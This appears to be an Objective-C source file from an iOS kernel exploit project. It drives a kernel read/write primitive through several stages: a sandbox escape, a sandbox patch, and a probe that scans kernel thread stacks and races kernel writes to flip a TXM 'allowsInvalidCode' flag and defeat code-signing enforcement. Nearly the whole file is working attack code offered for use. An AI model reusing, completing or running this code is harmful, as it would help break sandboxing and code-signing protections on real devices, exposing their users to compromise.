#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

#ifndef MAP_JIT
#define MAP_JIT 0x0800
#endif

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern kern_return_t vm_protect(vm_map_t target_task, vm_address_t address, vm_size_t size, boolean_t set_maximum, vm_prot_t new_protection);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gEVA = 0;
static volatile uint64_t gECycles = 0;
static volatile uint64_t gETid64 = 0;

static void* P1hWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    uint64_t tid = 0;
    pthread_threadid_np(pthread_self(), &tid);
    gETid64 = tid;

    // 1. Anonymous private page
    void* pAnon = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    // 2. Private file-backed executable mapping of our own main binary (gets real cs / PROT_EXEC entry flags)
    void* pFile = MAP_FAILED;
    int fd = -1;
    NSString* exePath = [[NSBundle mainBundle] executablePath];
    if (exePath) fd = open(exePath.UTF8String, O_RDONLY);
    if (fd >= 0) {
        off_t off = (off_t)(0x20000 & ~0x3fff);
        pFile = mmap(NULL, 0x10000, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, off);
        if (pFile == MAP_FAILED) {
            pFile = mmap(NULL, 0x10000, PROT_READ, MAP_PRIVATE, fd, off);
        }
    }
    // 3. MAP_JIT probe (do NOT execute anything from it; only check mapping/prot behavior)
    void* pJit = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON | MAP_JIT, -1, 0);
    int jitErr = errno;
    TXMP1_LOG(@"worker maps anon=%p file=%p jit=%p jitErr=%d fd=%d filePage=%p", pAnon, pFile, pJit, jitErr, fd,
              pFile != MAP_FAILED ? (void*)((uint64_t)pFile + 0x8000) : NULL);

    // Reserve 1MB fixed hint region for MAP_FIXED churn so it never touches other app allocations.
    uint8_t* reserve = (uint8_t*)mmap(NULL, 0x100000, PROT_NONE, MAP_PRIVATE | MAP_ANON, -1, 0);
    uintptr_t churnAddr = 0;
    if (reserve != MAP_FAILED) churnAddr = (uintptr_t)((uint64_t)reserve & ~0x3fffULL);

    gEVA = (uint64_t)pAnon;
    gEStage = 1;
    uint64_t cyc = 0;
    while (!gEStop) {
        if (gEStage == 10 || gEStage == 1) {
            // A. file-backed executable page protection toggles (strongest cs-associate trigger)
            if (pFile != MAP_FAILED) {
                void* fp = (void*)((uint64_t)pFile + 0x8000);
                mprotect(fp, 0x4000, PROT_READ);
                mprotect(fp, 0x4000, PROT_READ | PROT_EXEC);
                mprotect(fp, 0x4000, PROT_READ | PROT_WRITE);
            }
            // B. anonymous page mprotect + Mach vm_protect
            if (pAnon != MAP_FAILED) {
                mprotect(pAnon, 0x4000, PROT_READ | PROT_EXEC);
                vm_protect(mach_task_self(), (vm_address_t)pAnon, 0x4000, 0, PROT_READ | PROT_WRITE);
                mprotect(pAnon, 0x4000, PROT_READ | PROT_WRITE);
            }
            // C. MAP_JIT page mprotect if mapped
            if (pJit != MAP_FAILED) {
                mprotect(pJit, 0x4000, PROT_READ | PROT_EXEC);
                mprotect(pJit, 0x4000, PROT_READ | PROT_WRITE);
            }
            // D. MAP_FIXED mmap/munmap churn (triggers pmap enter/remove TXM selectors)
            if (churnAddr) {
                void* q = mmap((void*)churnAddr, 0x4000, PROT_READ | PROT_EXEC, MAP_PRIVATE | MAP_ANON | MAP_FIXED, -1, 0);
                if (q != MAP_FAILED) {
                    mprotect((void*)churnAddr, 0x4000, PROT_READ);
                    munmap((void*)churnAddr, 0x4000);
                }
            }
            cyc++;
            if ((cyc & 0xf) == 0) gECycles = cyc;
        } else {
            usleep(1000);
        }
    }
    gECycles = cyc;
    if (churnAddr) {
        // ensure churn slot unmapped before munmap of whole reserve block
        munmap((void*)churnAddr, 0x4000);
        munmap((void*)reserve, 0x100000);
    }
    if (pJit != MAP_FAILED) munmap(pJit, 0x4000);
    if (pFile != MAP_FAILED) munmap(pFile, 0x10000);
    if (fd >= 0) close(fd);
    if (pAnon != MAP_FAILED) munmap(pAnon, 0x4000);
    return NULL;
}

typedef struct {
    uint32_t off;
    uint32_t sel;
    uint32_t na;
    uint32_t d;
    int hits;
} P1hCand;

static int P1hCollectCandidates(uint64_t ksBase, uint64_t txmAS, P1hCand* list, int maxList) {
    uint8_t* buf = (uint8_t*)malloc(0x4000);
    memset(buf, 0, 0x4000);
    BOOL ok = krw_kreadbuf(ksBase, buf, 0x4000) == KRWStatusOK;
    int found = 0;
    if (ok) {
        for (uint32_t o = 0x40; o + 0x10 <= 0x4000; o += 8) {
            uint64_t q0 = *(uint64_t*)(buf + o);
            uint32_t sel = (uint32_t)(q0 & 0xffffffffULL);
            uint32_t hi = (uint32_t)(q0 >> 32);
            uint32_t na = *(uint32_t*)(buf + o + 0xc);
            if (sel < 1 || sel > 60 || hi != 0 || na < 1 || na > 7) continue;
            uint32_t d = (na * 8 + 15) & ~0xfU;
            if (o < d) continue;
            uint64_t arg0 = *(uint64_t*)(buf + o - d);
            if (arg0 != txmAS) continue;
            if (found < maxList) {
                list[found].off = o;
                list[found].sel = sel;
                list[found].na = na;
                list[found].d = d;
                list[found].hits = 1;
                found++;
            }
        }
    }
    free(buf);
    return found;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1h (multi-syscall TXM stack finder + arg0==txmAS selector-41 race)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly (no panic): %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", slide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          TXMP1_LOG(@"layout resolve failed");
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x", (unsigned long long)txmAS, asType24, allow0, csflags0);

      gEStage = 0; gEStop = 0; gEPort = 0; gEVA = 0; gECycles = 0; gETid64 = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1hWorker, NULL);
      for (int i = 0; i < 3000 && gEStage != 1; i++) usleep(1000);
      __sync_synchronize();
      gEStage = 10;
      for (int i = 0; i < 3000 && gECycles < 50; i++) usleep(1000);
      uint64_t cycBeforeScan = gECycles;
      usleep(50000);
      TXMP1_LOG(@"worker pre-scan cycles before=%llu after50ms=%llu (rate proves loop active)", (unsigned long long)cycBeforeScan, (unsigned long long)gECycles);

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      uint64_t ksBase = 0, ssCanon = 0, savedSP = 0, savedPC = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          ssCanon = RCDemoPointerForAccess(ssRaw);
          if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw + 0x4000 <= gKmapMax && ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000) {
              ksBase = ksRaw;
              TXMP1Read(ssCanon + 0x60, &savedSP, 8);
              TXMP1Read(ssCanon + 0x58, &savedPC, 8);
          }
      }
      TXMP1_LOG(@"wThreadPort=%#llx ok=%d ksBase=%#llx ssCanon=%#llx savedSP=%#llx savedPC=%#llx",
                (unsigned long long)wThreadPort, rok, (unsigned long long)ksBase, (unsigned long long)ssCanon,
                (unsigned long long)savedSP, (unsigned long long)savedPC);

      P1hCand agg[128]; int nAgg = 0;
      for (int snap = 0; snap < 4 && ksBase; snap++) {
          P1hCand cur[128];
          int n = P1hCollectCandidates(ksBase, txmAS, cur, 128);
          TXMP1_LOG(@"snapshot %d: found %d arg0==txmAS candidates", snap, n);
          for (int i = 0; i < n; i++) {
              BOOL foundExisting = NO;
              for (int j = 0; j < nAgg; j++) {
                  if (agg[j].off == cur[i].off) {
                      agg[j].hits++;
                      foundExisting = YES;
                      break;
                  }
              }
              if (!foundExisting && nAgg < 128) agg[nAgg++] = cur[i];
          }
          usleep(30000);
      }
      for (int i = 0; i < nAgg; i++) {
          uint64_t p = ksBase + agg[i].off;
          uint64_t liveQ0 = TXMP1Read64(p);
          uint32_t liveSel = (uint32_t)(liveQ0 & 0xffffffffULL);
          uint32_t liveNa = 0;
          TXMP1Read(p + 0xc, &liveNa, 4);
          uint64_t c1 = TXMP1Read64(p - agg[i].d + 8);
          uint64_t c2 = TXMP1Read64(p - agg[i].d + 16);
          TXMP1_LOG(@"cand p=%#llx off=%#x snapHits=%d initSel=%u liveSel=%u na=%u (liveNa=%u) d=%u cs[1]=%#llx cs[2]=%#llx",
                    (unsigned long long)p, agg[i].off, agg[i].hits, agg[i].sel, liveSel, agg[i].na, liveNa, agg[i].d,
                    (unsigned long long)c1, (unsigned long long)c2);
      }

      // Pick candidate with most snapshot hits, na 1..7, and still showing a plausible selector in 1..60 (or 0x29) with arg0==txmAS.
      uint64_t pAddr = 0;
      uint64_t origP0 = 0;
      int bestScore = -1;
      for (int i = 0; i < nAgg; i++) {
          uint64_t p = ksBase + agg[i].off;
          uint64_t q0 = TXMP1Read64(p);
          uint32_t s = (uint32_t)(q0 & 0xffffffffULL);
          uint32_t h = (uint32_t)(q0 >> 32);
          uint32_t na = 0; TXMP1Read(p + 0xc, &na, 4);
          if (h == 0 && na >= 1 && na <= 7 && (s >= 1 && s <= 60)) {
              uint64_t arg0 = TXMP1Read64(p - agg[i].d);
              if (arg0 == txmAS) {
                  int score = agg[i].hits * 100 - (int)s; // prefer multi-snapshot hits and higher original selector distance not relevant
                  if (score > bestScore) { bestScore = score; pAddr = p; origP0 = q0; }
              }
          }
      }
      TXMP1_LOG(@"selected pAddr=%#llx origP0=%#llx type24=%u allow0=%u", (unsigned long long)pAddr, origP0, asType24, allow0);

      BOOL hit = NO;
      uint64_t wOK = 0, wTry = 0;
      uint8_t allowAfter = allow0;
      if (pAddr && (origP0 >> 32) == 0 && asType24 != 1) {
          uint64_t modVal = (origP0 & 0xffffffff00000000ULL) | 0x29ULL;
          struct timespec tsStart, tsNow, tsLog;
          clock_gettime(CLOCK_MONOTONIC, &tsStart);
          tsLog = tsStart;
          while (1) {
              for (int i = 0; i < 128; i++) {
                  wTry++;
                  if (krw_kwrite64_exact_noreadback(pAddr, modVal) == KRWStatusOK) wOK++;
              }
              uint8_t ab = 0;
              if (krw_kreadbuf(txmAS + 0x30, &ab, 1) == KRWStatusOK) {
                  if (ab & 1) {
                      hit = YES;
                      allowAfter = ab;
                      TXMP1_LOG(@"RACE HIT DETECTED! allowsInvalidCode byte=%u after wOK=%llu (wTry=%llu) mprotectCycles=%llu",
                                ab, (unsigned long long)wOK, (unsigned long long)wTry, (unsigned long long)gECycles);
                      break;
                  }
              }
              clock_gettime(CLOCK_MONOTONIC, &tsNow);
              double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
              double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
              if (sinceLog >= 1.0) {
                  uint64_t liveP = TXMP1Read64(pAddr);
                  tsLog = tsNow;
                  TXMP1_LOG(@"race t=%.2fs wOK=%llu wTry=%llu liveP=%#llx allowByte=%u cyc=%llu",
                            elapsed, (unsigned long long)wOK, (unsigned long long)wTry, (unsigned long long)liveP,
                            ab, (unsigned long long)gECycles);
              }
              if (elapsed >= 12.0) {
                  TXMP1_LOG(@"race window ended (12s) wOK=%llu wTry=%llu allowByte=%u", (unsigned long long)wOK, (unsigned long long)wTry, ab);
                  break;
              }
          }
      }

      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      uint32_t csAfter = 0;
      TXMP1Read(procRO + 0x24, &csAfter, 4);
      TXMP1_LOG(@"POST race: cycles=%llu wOK=%llu allowByte after=%u (was %u) csflags=%#x hit=%d",
                (unsigned long long)gECycles, (unsigned long long)wOK, allowAfter, allow0, csAfter, hit);

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
